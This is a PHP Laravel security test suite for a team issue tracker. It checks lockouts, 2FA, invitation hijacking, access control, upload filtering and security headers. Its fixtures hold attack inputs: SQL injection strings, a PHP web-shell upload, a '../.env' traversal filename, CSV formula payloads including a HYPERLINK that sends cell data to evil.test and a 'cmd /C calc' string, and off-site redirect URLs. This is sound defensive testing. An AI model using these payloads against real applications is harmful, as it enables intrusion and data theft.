<?php

namespace Tests\Feature;

use App\Models\AppNotification;
use App\Models\Attachment;
use App\Models\Comment;
use App\Models\Issue;
use App\Models\LoginEvent;
use App\Models\Project;
use App\Models\Team;
use App\Models\TeamInvitation;
use App\Models\User;
use App\Support\Totp;
use Illuminate\Auth\Notifications\ResetPassword;
use Illuminate\Auth\Notifications\VerifyEmail;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Facades\URL;
use Illuminate\Support\Timebox;
use Tests\TestCase;

class SecurityTest extends TestCase
{
    use RefreshDatabase;

    private User $owner;

    private User $member;

    private User $outsider;

    private Team $team;

    private Project $project;

    private Issue $issue;

    protected function setUp(): void
    {
        parent::setUp();
        $this->app->instance(Timebox::class, new class extends Timebox
        {
            public function call(callable $callback, int $microseconds)
            {
                return $callback($this);
            }
        });
        $this->owner = User::factory()->create(['name' => 'Olivia Owner', 'password' => 'Secret123']);
        $this->member = User::factory()->create(['name' => 'Mia Member', 'password' => 'Secret123']);
        $this->outsider = User::factory()->create(['name' => 'Eve Attacker', 'password' => 'Secret123']);
        $this->team = Team::create(['name' => 'Core', 'owner_id' => $this->owner->id]);
        $this->team->members()->attach([$this->owner->id => ['role' => 'owner'], $this->member->id => ['role' => 'member']]);
        $this->project = Project::create(['team_id' => $this->team->id, 'name' => 'App', 'key' => 'APP', 'lead_id' => $this->owner->id]);
        $this->actingAs($this->owner)->post('/issues', ['project_id' => $this->project->id, 'title' => 'Secret roadmap'])->assertSessionHasNoErrors();
        $this->issue = Issue::latest('id')->first();
        auth()->logout();
        session()->flush();
    }

    public function actingAs($user, $guard = null)
    {
        session()->forget('password_hash_web');

        return parent::actingAs($user, $guard);
    }

    private function login(User $user, string $password = 'Secret123', string $ip = '10.0.0.1')
    {
        return $this->withServerVariables(['REMOTE_ADDR' => $ip])->post('/login', ['email' => $user->email, 'password' => $password]);
    }

    public function test_brute_force_on_one_account_is_locked_out(): void
    {
        foreach (range(1, 5) as $i) {
            $this->login($this->member, "wrong$i")->assertSessionHasErrors(['email' => 'These credentials do not match our records.']);
        }
        $this->login($this->member)->assertSessionHasErrors('email');
        $this->assertGuest();
        $this->assertStringContainsString('Too many failed sign-in attempts', session('errors')->first('email'));
        $this->assertTrue(LoginEvent::where('event', 'lockout')->exists());
    }

    public function test_distributed_credential_stuffing_locks_the_account_across_ips(): void
    {
        foreach (range(1, 10) as $i) {
            $this->login($this->member, "guess$i", "10.1.0.$i");
        }
        $this->login($this->member, 'Secret123', '172.16.0.99')->assertSessionHasErrors('email');
        $this->assertGuest();
        $this->assertTrue(AppNotification::where('user_id', $this->member->id)->where('title', 'like', '%temporarily locked%')->exists());
    }

    public function test_password_spraying_from_one_ip_is_blocked(): void
    {
        foreach (range(1, 10) as $i) {
            $this->post('/login', ['email' => "fast$i@victim.test", 'password' => 'Summer2026!'])->assertRedirect();
        }
        $this->post('/login', ['email' => 'fast11@victim.test', 'password' => 'Summer2026!'])->assertStatus(429);

        $this->withoutMiddleware(\Illuminate\Routing\Middleware\ThrottleRequests::class);
        foreach (range(11, 30) as $i) {
            $this->post('/login', ['email' => "slow$i@victim.test", 'password' => 'Summer2026!']);
        }
        $this->login($this->owner, 'Secret123', '127.0.0.1')->assertSessionHasErrors('email');
        $this->assertGuest();
    }

    public function test_login_does_not_reveal_which_emails_exist(): void
    {
        $unknown = $this->post('/login', ['email' => 'nobody@nowhere.test', 'password' => 'x'])->getSession()->get('errors')->first('email');
        $wrong = $this->login($this->member, 'nope', '10.9.9.9')->getSession()->get('errors')->first('email');
        $this->assertSame($unknown, $wrong);

        Notification::fake();
        $a = $this->post('/forgot-password', ['email' => 'nobody@nowhere.test'])->getSession()->get('status');
        $b = $this->post('/forgot-password', ['email' => $this->member->email])->getSession()->get('status');
        $this->assertSame($a, $b);
    }

    public function test_session_id_is_rotated_on_login_to_prevent_fixation(): void
    {
        $this->get('/login');
        $before = session()->getId();
        $this->login($this->member)->assertRedirect('/');
        $this->assertNotSame($before, session()->getId());
    }

    public function test_weak_passwords_and_mass_assignment_on_register_are_rejected(): void
    {
        foreach (['password', '12345678', 'alllowercase1', 'Short1'] as $weak) {
            $this->post('/register', ['name' => 'X', 'email' => 'weak@x.test', 'password' => $weak, 'password_confirmation' => $weak])->assertSessionHasErrors('password');
        }
        $this->post('/register', ['name' => 'X', 'email' => 'NEW@X.test', 'password' => 'Strong123', 'password_confirmation' => 'Strong123',
            'email_verified_at' => now(), 'two_factor_confirmed_at' => now(), 'id' => 999])->assertRedirect('/email/verify');
        $user = User::where('email', 'new@x.test')->firstOrFail();
        $this->assertNull($user->email_verified_at);
        $this->assertNull($user->two_factor_confirmed_at);
        $this->assertNotSame(999, $user->id);
    }

    public function test_totp_matches_rfc6238_reference_vector(): void
    {
        $this->assertSame('287082', Totp::code('GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ', 1));
        $this->assertSame('081804', Totp::code('GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ', 37037036));
    }

    public function test_two_factor_login_flow_blocks_wrong_replayed_and_brute_forced_codes(): void
    {
        $this->actingAs($this->member)->post('/profile/two-factor')->assertSessionHasErrors('password');
        $this->post('/profile/two-factor', ['password' => 'Secret123']);
        $secret = $this->member->fresh()->two_factor_secret;
        $this->post('/profile/two-factor/confirm', ['code' => '000000'])->assertSessionHasErrors('code');
        $this->post('/profile/two-factor/confirm', ['code' => Totp::code($secret, intdiv(time(), 30) - 1)])->assertSessionHas('recovery');
        $codes = session('recovery');
        $this->assertTrue($this->member->fresh()->hasTwoFactor());
        $this->assertStringNotContainsString($secret, json_encode($this->member->fresh()->toArray()));
        $this->post('/logout');

        $this->login($this->member)->assertRedirect('/two-factor-challenge');
        $this->assertGuest();
        $this->get('/')->assertRedirect('/login');

        $code = Totp::code($secret, intdiv(time(), 30));
        $this->post('/two-factor-challenge', ['code' => '123456'])->assertSessionHasErrors('code');
        $this->post('/two-factor-challenge', ['code' => $code])->assertRedirect('/');
        $this->assertAuthenticatedAs($this->member);
        $this->post('/logout');

        $this->login($this->member)->assertRedirect('/two-factor-challenge');
        $this->post('/two-factor-challenge', ['code' => $code])->assertSessionHasErrors('code');
        $this->assertGuest();

        $this->post('/two-factor-challenge', ['recovery_code' => $codes[0]])->assertRedirect('/');
        $this->assertAuthenticatedAs($this->member);
        $this->assertCount(7, $this->member->fresh()->two_factor_recovery_codes);
        $this->post('/logout');

        $this->login($this->member);
        $this->post('/two-factor-challenge', ['recovery_code' => $codes[0]])->assertSessionHasErrors('recovery_code');
        foreach (range(1, 4) as $i) {
            $this->post('/two-factor-challenge', ['code' => str_pad((string) $i, 6, '0')]);
        }
        $this->post('/two-factor-challenge', ['code' => Totp::code($secret, intdiv(time(), 30) + 1)])->assertSessionHasErrors('code');
        $this->assertStringContainsString('Too many attempts', session('errors')->first('code'));
        $this->assertGuest();
    }

    public function test_unverified_attacker_cannot_hijack_invitations_sent_to_someone_elses_email(): void
    {
        $this->actingAs($this->owner)->post("/teams/{$this->team->id}/invitations", ['email' => 'cto@company.test', 'role' => 'admin']);
        $invite = TeamInvitation::where('email', 'cto@company.test')->firstOrFail();
        auth()->logout();

        Notification::fake();
        $this->post('/register', ['name' => 'Fake CTO', 'email' => 'cto@company.test', 'password' => 'Attack123', 'password_confirmation' => 'Attack123']);
        $fake = User::where('email', 'cto@company.test')->firstOrFail();
        Notification::assertSentTo($fake, VerifyEmail::class);

        $this->post("/invitations/{$invite->id}/accept")->assertRedirect('/email/verify');
        $this->get("/teams/{$this->team->id}")->assertRedirect('/email/verify');
        $this->get('/')->assertRedirect('/email/verify');
        $this->assertNull($this->team->roleOf($fake));
        $this->assertSame('pending', $invite->fresh()->status);
    }

    public function test_verified_attacker_cannot_switch_email_to_steal_an_invitation(): void
    {
        $this->actingAs($this->owner)->post("/teams/{$this->team->id}/invitations", ['email' => 'cfo@company.test', 'role' => 'admin']);
        $invite = TeamInvitation::where('email', 'cfo@company.test')->firstOrFail();

        Notification::fake();
        $this->actingAs($this->outsider)->put('/profile', ['name' => 'Eve', 'email' => 'cfo@company.test'])->assertSessionHasErrors('current_password');
        $this->put('/profile', ['name' => 'Eve', 'email' => 'cfo@company.test', 'current_password' => 'Secret123'])->assertRedirect('/email/verify');
        $this->assertNull($this->outsider->fresh()->email_verified_at);
        $this->post("/invitations/{$invite->id}/accept")->assertRedirect('/email/verify');
        $this->assertNull($this->team->roleOf($this->outsider));
    }

    public function test_tampered_or_unsigned_verification_links_are_rejected(): void
    {
        $user = User::factory()->unverified()->create();
        $this->actingAs($user);
        $this->get("/email/verify/{$user->id}/".sha1($user->email))->assertForbidden();
        $forged = URL::temporarySignedRoute('verification.verify', now()->addHour(), ['id' => $user->id, 'hash' => sha1('other@x.test')], false);
        $this->get($forged)->assertForbidden();
        $other = URL::temporarySignedRoute('verification.verify', now()->addHour(), ['id' => $this->member->id, 'hash' => sha1($this->member->email)], false);
        $this->get($other)->assertForbidden();
        $this->assertNull($user->fresh()->email_verified_at);

        $good = URL::temporarySignedRoute('verification.verify', now()->addHour(), ['id' => $user->id, 'hash' => sha1($user->email)], false);
        $this->get($good)->assertRedirect('/');
        $this->assertNotNull($user->fresh()->email_verified_at);
    }

    public function test_password_reset_links_cannot_be_poisoned_with_a_fake_host_header(): void
    {
        Notification::fake();
        $this->withHeaders(['Host' => 'evil.example', 'X-Forwarded-Host' => 'evil.example'])->post('/forgot-password', ['email' => $this->member->email]);
        Notification::assertSentTo($this->member, ResetPassword::class, function ($n) {
            $url = $n->toMail($this->member)->actionUrl;
            $this->assertStringStartsWith(rtrim(config('app.url'), '/').'/reset-password/', $url);
            $this->assertStringNotContainsString('evil.example', $url);

            return true;
        });
    }

    public function test_password_change_requires_current_password_and_kills_other_sessions(): void
    {
        DB::table('sessions')->insert(['id' => 'stolen-session', 'user_id' => $this->member->id, 'ip_address' => '6.6.6.6', 'user_agent' => 'curl', 'payload' => '', 'last_activity' => time()]);
        $this->actingAs($this->member)->put('/profile', ['name' => 'Mia', 'email' => $this->member->email, 'password' => 'Hijack123', 'password_confirmation' => 'Hijack123'])
            ->assertSessionHasErrors('current_password');
        $this->put('/profile', ['name' => 'Mia', 'email' => $this->member->email, 'password' => 'Hijack123', 'password_confirmation' => 'Hijack123', 'current_password' => 'wrong'])
            ->assertSessionHasErrors('current_password');
        $this->put('/profile', ['name' => 'Mia', 'email' => $this->member->email, 'password' => 'Better123', 'password_confirmation' => 'Better123', 'current_password' => 'Secret123'])
            ->assertSessionHasNoErrors();
        $this->assertDatabaseMissing('sessions', ['id' => 'stolen-session']);
        $this->assertTrue(LoginEvent::where(['user_id' => $this->member->id, 'event' => 'password_changed'])->exists());
    }

    public function test_password_confirmation_endpoints_are_rate_limited(): void
    {
        $this->actingAs($this->member);
        foreach (range(1, 5) as $i) {
            $this->delete('/profile/sessions', ['password' => "guess$i"])->assertSessionHasErrors('password');
        }
        $this->delete('/profile/sessions', ['password' => 'Secret123'])->assertStatus(429);
    }

    public function test_outsider_cannot_read_or_modify_another_teams_data(): void
    {
        $this->actingAs($this->owner)->post("/issues/{$this->issue->id}/comments", ['body' => 'Internal note']);
        $comment = Comment::firstOrFail();
        Storage::fake();
        $this->post("/issues/{$this->issue->id}/attachments", ['file' => UploadedFile::fake()->create('plan.pdf', 10)]);
        $attachment = Attachment::firstOrFail();
        $this->post("/issues/{$this->issue->id}/worklogs", ['time' => '1h', 'started_on' => now()->toDateString()]);
        $worklog = $this->issue->worklogs()->firstOrFail();
        $status = $this->project->statuses()->first();

        $this->actingAs($this->outsider);
        $id = $this->issue->id;
        $this->get("/issues/$id")->assertForbidden();
        $this->getJson("/issues/$id")->assertForbidden();
        $this->put("/issues/$id", ['title' => 'pwned'])->assertForbidden();
        $this->delete("/issues/$id")->assertForbidden();
        $this->post("/issues/$id/comments", ['body' => 'x'])->assertForbidden();
        $this->put("/comments/{$comment->id}", ['body' => 'x'])->assertForbidden();
        $this->delete("/comments/{$comment->id}")->assertForbidden();
        $this->get("/attachments/{$attachment->id}")->assertForbidden();
        $this->delete("/attachments/{$attachment->id}")->assertForbidden();
        $this->delete("/worklogs/{$worklog->id}")->assertForbidden();
        $this->post("/issues/$id/watch")->assertForbidden();
        $this->post("/issues/$id/clone")->assertForbidden();
        $this->post("/issues/$id/restore")->assertForbidden();
        $this->get("/projects/{$this->project->id}")->assertForbidden();
        $this->get("/projects/{$this->project->id}/settings")->assertForbidden();
        $this->get("/projects/{$this->project->id}/reports")->assertForbidden();
        $this->get("/projects/{$this->project->id}/meta")->assertForbidden();
        $this->get("/teams/{$this->team->id}")->assertForbidden();
        $this->post('/issues', ['project_id' => $this->project->id, 'title' => 'spam'])->assertForbidden();
        $this->post('/issues/move', ['status_id' => $status->id, 'ids' => [$id]])->assertForbidden();
        $this->post('/filters', ['name' => 'x', 'project_id' => $this->project->id])->assertForbidden();

        $this->post('/issues/bulk', ['ids' => [$id], 'action' => 'delete']);
        $this->post('/issues/bulk', ['ids' => [$id], 'action' => 'update', 'data' => ['priority' => 'lowest']]);
        $this->assertNotSame('lowest', $this->issue->fresh()?->priority);
        $this->assertNotNull($this->issue->fresh());

        $own = Team::create(['name' => 'Eve team', 'owner_id' => $this->outsider->id]);
        $own->members()->attach($this->outsider->id, ['role' => 'owner']);
        $evilProject = Project::create(['team_id' => $own->id, 'name' => 'Evil', 'key' => 'EVL', 'lead_id' => $this->outsider->id]);
        $this->post('/issues', ['project_id' => $evilProject->id, 'title' => 'Bait'])->assertSessionHasNoErrors();
        $bait = Issue::latest('id')->first();
        $this->post("/issues/{$bait->id}/links", ['type' => 'blocks', 'target_id' => $id])->assertNotFound();
        $this->put("/issues/{$bait->id}", ['parent_id' => $id])->assertStatus(422);
        $this->put("/issues/{$bait->id}", ['assignee_id' => $this->member->id])->assertStatus(422);
        $this->put("/projects/{$evilProject->id}", ['name' => 'Evil', 'lead_id' => $this->owner->id])->assertStatus(422);

        $this->assertStringNotContainsString('Secret roadmap', $this->get('/issues/search?q=Secret')->getContent());
        $this->assertStringNotContainsString('Secret roadmap', $this->get('/issues/export')->streamedContent());
        $this->assertStringNotContainsString('Secret roadmap', json_encode($this->get('/issues?q=Secret')->viewData('page')));
        $this->assertSame('Secret roadmap', $this->issue->fresh()->title);
    }

    public function test_linked_issue_details_are_hidden_from_users_without_access(): void
    {
        $other = Team::create(['name' => 'Other', 'owner_id' => $this->owner->id]);
        $other->members()->attach($this->owner->id, ['role' => 'owner']);
        $hidden = Project::create(['team_id' => $other->id, 'name' => 'Hidden', 'key' => 'HID', 'lead_id' => $this->owner->id]);
        $this->actingAs($this->owner)->post('/issues', ['project_id' => $hidden->id, 'title' => 'Acquisition plan']);
        $target = Issue::latest('id')->first();
        $this->post("/issues/{$this->issue->id}/links", ['type' => 'relates', 'target_id' => $target->id])->assertSessionHasNoErrors();

        $this->assertStringContainsString('Acquisition plan', $this->getJson("/issues/{$this->issue->id}")->getContent());
        $this->assertStringNotContainsString('Acquisition plan', $this->actingAs($this->member)->getJson("/issues/{$this->issue->id}")->getContent());
    }

    public function test_members_cannot_escalate_privileges(): void
    {
        $this->actingAs($this->member);
        $t = $this->team->id;
        $this->put("/teams/$t/members/{$this->member->id}", ['role' => 'admin'])->assertForbidden();
        $this->put("/teams/$t/members/{$this->member->id}", ['role' => 'owner'])->assertForbidden();
        $this->delete("/teams/$t/members/{$this->owner->id}")->assertForbidden();
        $this->post("/teams/$t/code")->assertForbidden();
        $this->post("/teams/$t/invitations", ['email' => 'friend@x.test', 'role' => 'admin'])->assertForbidden();
        $this->delete("/teams/$t")->assertForbidden();
        $this->put("/projects/{$this->project->id}", ['name' => 'Hacked'])->assertForbidden();
        $this->delete("/projects/{$this->project->id}")->assertForbidden();
        $this->post("/projects/{$this->project->id}/statuses", ['name' => 'X', 'category' => 'todo'])->assertForbidden();
        $this->delete("/issues/{$this->issue->id}")->assertForbidden();
        $this->assertSame('member', $this->team->roleOf($this->member));

        $this->team->members()->updateExistingPivot($this->member->id, ['role' => 'admin']);
        $this->put("/teams/$t/members/{$this->member->id}", ['role' => 'owner'])->assertStatus(403);
        $this->delete("/teams/$t/members/{$this->owner->id}")->assertStatus(422);
        $this->delete("/teams/$t")->assertForbidden();
        $this->assertSame($this->owner->id, $this->team->fresh()->owner_id);
    }

    public function test_removed_member_loses_access_to_their_old_content(): void
    {
        $this->actingAs($this->member)->post("/issues/{$this->issue->id}/comments", ['body' => 'Mine']);
        $comment = Comment::firstOrFail();
        $this->team->members()->detach($this->member->id);
        $this->put("/comments/{$comment->id}", ['body' => 'Leaking after removal'])->assertForbidden();
        $this->delete("/comments/{$comment->id}")->assertForbidden();
        $this->assertSame('Mine', $comment->fresh()->body);
    }

    public function test_sql_injection_payloads_are_treated_as_plain_data(): void
    {
        $this->actingAs($this->member);
        $payloads = ["' OR 1=1 -- ", '1; DROP TABLE users; --', "\" OR \"\"=\"", "1' UNION SELECT password FROM users --", '%', '_'];
        foreach ($payloads as $p) {
            foreach (['q', 'assignee', 'label', 'sort', 'type', 'priority', 'project_id', 'category'] as $field) {
                $this->get('/issues?'.http_build_query([$field => $p]))->assertOk();
            }
            $this->get('/issues/search?'.http_build_query(['q' => $p, 'exclude' => $p]))->assertOk();
            $this->get('/issues?q[]=1&sort[]=x')->assertOk();
        }
        $this->assertSame(3, User::count());
        $this->post('/issues', ['project_id' => $this->project->id, 'title' => "Robert'); DROP TABLE issues;--"])->assertSessionHasNoErrors();
        $this->assertDatabaseHas('issues', ['title' => "Robert'); DROP TABLE issues;--"]);
    }

    public function test_issue_mass_assignment_cannot_spoof_ownership_or_keys(): void
    {
        $this->actingAs($this->member)->post('/issues', ['project_id' => $this->project->id, 'title' => 'Spoof',
            'reporter_id' => $this->owner->id, 'key' => 'APP-999', 'number' => 999, 'time_spent' => 99999, 'resolved_at' => now()]);
        $issue = Issue::latest('id')->first();
        $this->assertSame($this->member->id, $issue->reporter_id);
        $this->assertNotSame('APP-999', $issue->key);
        $this->assertSame(0, (int) $issue->time_spent);

        $this->put("/issues/{$issue->id}", ['project_id' => 999, 'reporter_id' => $this->owner->id, 'key' => 'X-1']);
        $this->assertSame($this->project->id, $issue->fresh()->project_id);
        $this->assertSame($this->member->id, $issue->fresh()->reporter_id);
    }

    public function test_malicious_uploads_are_blocked_and_stored_safely(): void
    {
        Storage::fake();
        $this->actingAs($this->member);
        $url = "/issues/{$this->issue->id}/attachments";
        foreach (['shell.php', 'shell.PHTML', 'x.phar', 'run.exe', 'page.html', 'image.svg', '.htaccess', 'shell.php.jpg'] as $name) {
            $this->post($url, ['file' => UploadedFile::fake()->createWithContent($name, 'payload')])->assertStatus(422);
        }
        $shell = tempnam(sys_get_temp_dir(), 'up');
        file_put_contents($shell, "<?php echo 'pwned'; ?>");
        $this->post($url, ['file' => new UploadedFile($shell, 'avatar.jpg', 'image/jpeg', null, true)])->assertStatus(422);
        @unlink($shell);
        $this->assertSame(0, Attachment::count());

        $this->post($url, ['file' => UploadedFile::fake()->createWithContent('../../../.env.txt', 'hello')])->assertSessionHasNoErrors();
        $a = Attachment::firstOrFail();
        $this->assertStringStartsWith("attachments/{$this->issue->id}/", $a->path);
        $this->assertStringNotContainsString('..', $a->path.$a->name);
        $this->assertMatchesRegularExpression('#^attachments/\d+/[A-Za-z0-9]{40}\.txt$#', $a->path);

        $res = $this->get("/attachments/{$a->id}")->assertOk();
        $this->assertStringContainsString('attachment', $res->headers->get('Content-Disposition'));
        $this->assertSame('nosniff', $res->headers->get('X-Content-Type-Options'));
        $this->assertStringContainsString('sandbox', $res->headers->get('Content-Security-Policy'));
    }

    public function test_csv_export_neutralises_formula_injection(): void
    {
        $this->actingAs($this->member)->post('/issues', ['project_id' => $this->project->id, 'title' => '=HYPERLINK("http://evil.test?x="&A1,"Click")']);
        $this->post('/issues', ['project_id' => $this->project->id, 'title' => '@SUM(1+1)*cmd|\' /C calc\'!A0']);
        $csv = $this->get('/issues/export')->streamedContent();
        $this->assertStringContainsString("'=HYPERLINK", $csv);
        $this->assertStringContainsString("'@SUM", $csv);
        $this->assertDoesNotMatchRegularExpression('/(^|,)"?[=@]/m', $csv);
    }

    public function test_notification_links_cannot_redirect_off_site(): void
    {
        foreach (['//evil.test/phish', 'https://evil.test', '/\\evil.test', 'javascript:alert(1)'] as $url) {
            $n = AppNotification::create(['user_id' => $this->member->id, 'title' => 'x', 'url' => $url]);
            $this->actingAs($this->member)->get("/notifications/{$n->id}")->assertRedirect(route('notifications.index'));
        }
        $theirs = AppNotification::create(['user_id' => $this->owner->id, 'title' => 'private', 'url' => '/']);
        $this->get("/notifications/{$theirs->id}")->assertForbidden();
    }

    public function test_security_headers_and_csp_nonce_are_sent(): void
    {
        $res = $this->get('/login')->assertOk();
        $csp = $res->headers->get('Content-Security-Policy');
        preg_match("/'nonce-([^']+)'/", $csp, $m);
        $this->assertNotEmpty($m[1] ?? null);
        $this->assertStringContainsString("frame-ancestors 'none'", $csp);
        $this->assertStringContainsString("object-src 'none'", $csp);
        $this->assertStringNotContainsString('unsafe-eval', $csp);
        $this->assertStringNotContainsString("script-src 'self' 'unsafe-inline'", $csp);
        $this->assertSame('DENY', $res->headers->get('X-Frame-Options'));
        $this->assertSame('nosniff', $res->headers->get('X-Content-Type-Options'));
        $this->assertNotNull($res->headers->get('Referrer-Policy'));
        $this->assertStringContainsString('nonce="'.$m[1].'"', $res->getContent());

        $this->actingAs($this->member)->get('/')->assertHeader('Cache-Control', 'no-store, private');
    }

    public function test_sensitive_fields_never_reach_the_browser(): void
    {
        $this->member->forceFill(['two_factor_secret' => Totp::secret(), 'two_factor_recovery_codes' => ['aaaaa-bbbbb']])->save();
        $page = json_encode($this->actingAs($this->owner)->get("/teams/{$this->team->id}")->viewData('page'));
        $json = $this->getJson("/issues/{$this->issue->id}")->getContent();
        foreach ([$page, $json] as $out) {
            $this->assertStringNotContainsString('password', strtolower(str_replace(['"password_confirmation"'], '', $out)));
            $this->assertStringNotContainsString('two_factor', $out);
            $this->assertStringNotContainsString('remember_token', $out);
        }
        $raw = DB::table('users')->where('id', $this->member->id)->value('two_factor_secret');
        $this->assertStringNotContainsString($this->member->two_factor_secret, $raw);
    }
}
